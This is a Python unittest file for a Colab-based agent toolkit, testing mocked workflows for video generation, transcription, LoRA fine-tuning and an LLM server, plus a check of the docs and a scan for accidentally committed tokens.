    polls = sum(1 for l in open({str(call_log)!r}, encoding="utf-8") if "run_background.py status" in l)
    if polls == 1:
        print(json.dumps({{"prompt_id": "p1", "state": "running"}}))
    else:
        print(json.dumps({{"prompt_id": "p1", "state": "completed", "files": [{{"kind": "videos", "filename": "minimax.mp4", "subfolder": "sub", "type": "output"}}]}}))
elif "download" in args:
    pathlib.Path(args[-1]).write_bytes(b"MP4")
else:
    print("ok")
""",
                )
                env = os.environ.copy()
                env["COLAB_BIN"] = str(mock_colab)
                env["COLAB_SESSIONS_DIR"] = str(sessions_dir)
                r_sh = subprocess.run(
                    [
                        str(REPO_ROOT / "workflows/comfyui-minimax/run.sh"),
                        "--workflow",
                        str(wf_json),
                        "--input-image",
                        str(in_img),
                        "--output-dir",
                        str(out_dir),
                        "--poll-interval",
                        "0",
                        "--job",
                        "cmfy",
                        "--snipe-interval",
                        "0",
                    ],
                    env=env,
                    capture_output=True,
                    text=True,
                )
                self.assertEqual(r_sh.returncode, 0, r_sh.stderr)
                self.assertEqual((out_dir / "minimax.mp4").read_bytes(), b"MP4")
        finally:
            server.shutdown()
            server.server_close()

    def test_keyframe_bridge_helpers(self) -> None:
        kf = load_module("extract_keyframes", "workflows/keyframe-bridge/extract_keyframes.py")
        self.assertEqual(kf.compute_timestamps(10.0, 1), [5.0])
        self.assertEqual(kf.compute_timestamps(10.0, 3), [0.8, 5.0, 9.2])

        r_bad_cnt = subprocess.run(
            [sys.executable, str(REPO_ROOT / "workflows/keyframe-bridge/extract_keyframes.py"), "--input", "x.mp4", "--count", "0"],
            capture_output=True,
            text=True,
        )
        self.assertEqual(r_bad_cnt.returncode, 2)

        r_bad_ts = subprocess.run(
            [sys.executable, str(REPO_ROOT / "workflows/keyframe-bridge/extract_keyframes.py"), "--input", "x.mp4", "--timestamps", "-1,2"],
            capture_output=True,
            text=True,
        )
        self.assertEqual(r_bad_ts.returncode, 2)

        r_stitch = subprocess.run(
            [str(REPO_ROOT / "workflows/keyframe-bridge/stitch_segments.sh"), "--output", "out.mp4", "only_one.mp4"],
            capture_output=True,
            text=True,
        )
        self.assertEqual(r_stitch.returncode, 2)

    def test_batch_whisper_resumable_mock(self) -> None:
        tb = load_module("transcribe_batch", "workflows/batch-whisper/transcribe_batch.py")
        self.assertEqual(tb.fmt_srt_ts(3661.25), "01:01:01,250")

        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            call_log = tmp_path / "whisper_calls.jsonl"
            sessions_dir = tmp_path / "sessions"
            in_dir = tmp_path / "media"
            out_dir = tmp_path / "srt"
            in_dir.mkdir()
            (in_dir / "clip1.mp3").write_bytes(b"MP3")

            mock_colab = make_mock_colab(
                tmp_path,
                f"""
import io, json, pathlib, sys, tarfile
args = sys.argv[1:]
with open({str(call_log)!r}, "a", encoding="utf-8") as fh:
    fh.write(json.dumps(args) + "\\n")
if "download" in args:
    out_tar = pathlib.Path(args[-1])
    with tarfile.open(out_tar, "w:gz") as tf:
        data = b"1\\n00:00:00,000 --> 00:00:01,000\\nhello\\n"
        info = tarfile.TarInfo("clip1.srt")
        info.size = len(data)
        tf.addfile(info, io.BytesIO(data))
print("ok")
""",
            )
            env = os.environ.copy()
            env["COLAB_BIN"] = str(mock_colab)
            env["COLAB_SESSIONS_DIR"] = str(sessions_dir)

            res1 = subprocess.run(
                [
                    str(REPO_ROOT / "workflows/batch-whisper/run.sh"),
                    "--input-dir",
                    str(in_dir),
                    "--output-dir",
                    str(out_dir),
                    "--job",
                    "wh1",
                    "--snipe-interval",
                    "0",
                ],
                env=env,
                capture_output=True,
                text=True,
            )
            self.assertEqual(res1.returncode, 0, res1.stderr)
            self.assertTrue((out_dir / "clip1.srt").is_file())
            self.assertGreater(len(call_log.read_text(encoding="utf-8").splitlines()), 0)

            # Second run with existing .srt must skip GPU allocation (0 colab calls)
            call_log.unlink()
            res2 = subprocess.run(
                [
                    str(REPO_ROOT / "workflows/batch-whisper/run.sh"),
                    "--input-dir",
                    str(in_dir),
                    "--output-dir",
                    str(out_dir),
                    "--job",
                    "wh2",
                ],
                env=env,
                capture_output=True,
                text=True,
            )
            self.assertEqual(res2.returncode, 0, res2.stderr)
            self.assertIn("0 CU", res2.stderr)
            self.assertFalse(call_log.exists())

    def test_lora_finetune_prepare_and_mock_run(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            raw_jsonl = tmp_path / "corpus.jsonl"
            rows = [
                json.dumps({"instruction": "Summarize the following deployment checklist.", "input": "Step 1: check usage", "output": "Verify Colab balance before allocating."}),
                json.dumps({"instruction": "Summarize the following deployment checklist.", "input": "Step 1: check usage", "output": "Verify Colab balance before allocating."}),  # duplicate
                json.dumps({"messages": [{"role": "user", "content": "How do I isolate Colab jobs safely?"}, {"role": "assistant", "content": "Pass --config before the subcommand."}]}),
                json.dumps({"messages": [{"role": "user", "content": "hi"}, {"role": "assistant", "content": "ok"}]}),  # too short
                "{invalid-json",
                json.dumps({"instruction": "Explain GPU sniping with retry zero.", "output": "Set COLAB_CLI_ASSIGN_RETRIES=0 to fail fast on 503."}),
                json.dumps({"messages": [{"role": "user", "content": "Explain safety fuse."}, {"role": "assistant", "content": "Run a detached timer calling colab stop --all."}]}),
            ]
            raw_jsonl.write_text("\n".join(rows) + "\n", encoding="utf-8")

            prep_dir = tmp_path / "prep"
            stats_path = tmp_path / "stats.json"
            res_prep = subprocess.run(
                [
                    sys.executable,
                    str(REPO_ROOT / "workflows/lora-finetune/prepare_dataset.py"),
                    "--input",
                    str(raw_jsonl),
                    "--output-dir",
                    str(prep_dir),
                    "--eval-ratio",
                    "0.25",
                    "--stats-json",
                    str(stats_path),
                ],
                capture_output=True,
                text=True,
            )
            self.assertEqual(res_prep.returncode, 0, res_prep.stderr)
            stats = json.loads(stats_path.read_text(encoding="utf-8"))
            self.assertEqual(stats["kept_samples"], 4)
            self.assertEqual(stats["duplicates"], 1)
            self.assertEqual(stats["too_short"], 1)
            self.assertEqual(stats["invalid_json"], 1)
            self.assertEqual(stats["train_samples"], 3)
            self.assertEqual(stats["eval_samples"], 1)

            # Empty/invalid dataset fails with exit 2
            empty_jsonl = tmp_path / "empty.jsonl"
            empty_jsonl.write_text("{bad\n", encoding="utf-8")
            res_empty = subprocess.run(
                [sys.executable, str(REPO_ROOT / "workflows/lora-finetune/prepare_dataset.py"), "--input", str(empty_jsonl)],
                capture_output=True,
                text=True,
            )
            self.assertEqual(res_empty.returncode, 2)

            # train_lora.py --help works without ML libraries
            res_help = subprocess.run(
                [sys.executable, str(REPO_ROOT / "workflows/lora-finetune/train_lora.py"), "--help"],
                capture_output=True,
                text=True,
            )
            self.assertEqual(res_help.returncode, 0, res_help.stderr)

            # End-to-end mocked run.sh
            call_log = tmp_path / "lora_calls.jsonl"
            sessions_dir = tmp_path / "sessions"
            adapter_dir = tmp_path / "adapter"
            mock_colab = make_mock_colab(
                tmp_path,
                f"""
import io, json, pathlib, sys, tarfile
args = sys.argv[1:]
stdin_data = sys.stdin.read() if not sys.stdin.isatty() else ""
with open({str(call_log)!r}, "a", encoding="utf-8") as fh:
    fh.write(json.dumps({{"args": args, "stdin": stdin_data}}) + "\\n")
if "download" in args:
    with tarfile.open(pathlib.Path(args[-1]), "w:gz") as tf:
        data = b'{{"peft_type": "LORA"}}'
        info = tarfile.TarInfo("adapter_config.json")
        info.size = len(data)
        tf.addfile(info, io.BytesIO(data))
print("ok")
""",
            )
            env = os.environ.copy()
            env["COLAB_BIN"] = str(mock_colab)
            env["COLAB_SESSIONS_DIR"] = str(sessions_dir)
            res_run = subprocess.run(
                [
                    str(REPO_ROOT / "workflows/lora-finetune/run.sh"),
                    "--dataset",
                    str(raw_jsonl),
                    "--output-dir",
                    str(adapter_dir),
                    "--job",
                    "lorajob",
                    "--snipe-interval",
                    "0",
                ],
                env=env,
                capture_output=True,
                text=True,
            )
            self.assertEqual(res_run.returncode, 0, res_run.stderr)
            self.assertTrue((adapter_dir / "adapter_config.json").is_file())
            calls = [json.loads(line) for line in call_log.read_text(encoding="utf-8").splitlines()]
            self.assertTrue(any("--smoke-steps 5" in c["stdin"] for c in calls))
            self.assertTrue(any("stop" in c["args"] for c in calls))

    def test_g4_llm_server_mock_run(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            call_log = tmp_path / "g4_calls.jsonl"
            sessions_dir = tmp_path / "sessions"
            mock_colab = make_mock_colab(
                tmp_path,
                f"""
import json, sys
args = sys.argv[1:]
stdin_data = sys.stdin.read() if not sys.stdin.isatty() else ""
with open({str(call_log)!r}, "a", encoding="utf-8") as fh:
    fh.write(json.dumps({{"args": args, "stdin": stdin_data}}) + "\\n")
print("ok")
""",
            )
            env = os.environ.copy()
            env["COLAB_BIN"] = str(mock_colab)
            env["COLAB_SESSIONS_DIR"] = str(sessions_dir)
            res = subprocess.run(
                [
                    str(REPO_ROOT / "workflows/g4-llm-server/run.sh"),
                    "--model",
                    "Qwen/Qwen2.5-Coder-32B-Instruct-AWQ",
                    "--fuse",
                    "2h",
                    "--tunnel",
                    "--job",
                    "g4test",
                    "--snipe-interval",
                    "0",
                ],
                env=env,
                capture_output=True,
                text=True,
            )
            self.assertEqual(res.returncode, 0, res.stderr)
            calls = [json.loads(line) for line in call_log.read_text(encoding="utf-8").splitlines()]
            self.assertTrue(any("upload" in c["args"] and "/content/serve_remote.sh" in c["args"] for c in calls))
            self.assertTrue(any("serve_remote.sh" in c["stdin"] for c in calls))
            self.assertTrue(any("ssh" in c["args"] and "8000:127.0.0.1:8000" in c["args"] for c in calls))
            self.assertTrue(any("stop" in c["args"] for c in calls))
            self.assertFalse((sessions_dir / "g4test.fuse.pid").exists())

    def test_aria2_manifest_format(self) -> None:
        manifest = (REPO_ROOT / "workflows/comfyui-minimax/models.aria2.txt").read_text(encoding="utf-8")
        lines = [line.rstrip() for line in manifest.splitlines() if line.strip() and not line.lstrip().startswith("#")]
        self.assertGreaterEqual(len(lines), 15)
        idx = 0
        url_count = 0
        while idx < len(lines):
            url_line = lines[idx]
            self.assertRegex(
                url_line,
                r"^https://huggingface\.co/Comfy-Org/MiniMax-H3/resolve/main/.+\.safetensors$",
            )
            self.assertLess(idx + 2, len(lines), f"Missing dir=/out= lines after {url_line}")
            self.assertTrue(lines[idx + 1].strip().startswith("dir=/content/ComfyUI/models/"))
            self.assertTrue(lines[idx + 2].strip().startswith("out="))
            self.assertTrue(lines[idx + 2].strip().endswith(".safetensors"))
            url_count += 1
            idx += 3
        self.assertEqual(url_count, 5)

    def test_docs_and_skill_integrity(self) -> None:
        required_docs = [
            "README.md",
            "README.id.md",
            "SKILL.md",
            "CHANGELOG.md",
            "LICENSE",
            ".gitignore",
            ".github/workflows/ci.yml",
            "docs/gpu-guide.md",
            "docs/gpu-guide.id.md",
            "docs/agent-rules.md",
            "scripts/stop-all.sh",
            "workflows/upscale-realesrgan/README.md",
            "workflows/blender-fpv-render/README.md",
            "workflows/comfyui-minimax/README.md",
            "workflows/comfyui-minimax/run.sh",
            "workflows/keyframe-bridge/README.md",
            "workflows/lora-finetune/README.md",
            "workflows/batch-whisper/README.md",
            "workflows/g4-llm-server/README.md",
        ]
        for rel in required_docs:
            p = REPO_ROOT / rel
            self.assertTrue(p.is_file(), f"Missing file: {rel}")
            self.assertGreater(p.stat().st_size, 100, f"File too small: {rel}")

        skill_text = (REPO_ROOT / "SKILL.md").read_text(encoding="utf-8")
        self.assertRegex(skill_text, r"\A---\nname:\s*colab-agent-kit\ndescription:\s*.+\n---\n")

        readme_en = (REPO_ROOT / "README.md").read_text(encoding="utf-8")
        readme_id = (REPO_ROOT / "README.id.md").read_text(encoding="utf-8")
        self.assertIn("README.id.md", readme_en)
        self.assertIn("README.md", readme_id)
        self.assertIn("leaf_sanren", readme_en)
        self.assertIn("leaf_sanren", readme_id)
        self.assertIn("workflows/lora-finetune", readme_en)
        self.assertIn("workflows/g4-llm-server", readme_en)
        self.assertIn("scripts/stop-all.sh", readme_en)
        self.assertIn("workflows/lora-finetune", readme_id)
        self.assertIn("workflows/g4-llm-server", readme_id)
        self.assertIn("scripts/stop-all.sh", readme_id)

        # Ensure no secret-like tokens were accidentally committed in tracked docs/scripts
        secret_regex = re.compile(r"(ghp_[A-Za-z0-9]{20,}|AIza[0-9A-Za-z_-]{30,}|sk-[A-Za-z0-9]{24,})")
        for path in REPO_ROOT.rglob("*"):
            if ".git" in path.parts or not path.is_file():
                continue
            text = path.read_text(encoding="utf-8", errors="ignore")
            self.assertIsNone(secret_regex.search(text), f"Potential secret found in {path}")


if __name__ == "__main__":
    unittest.main()
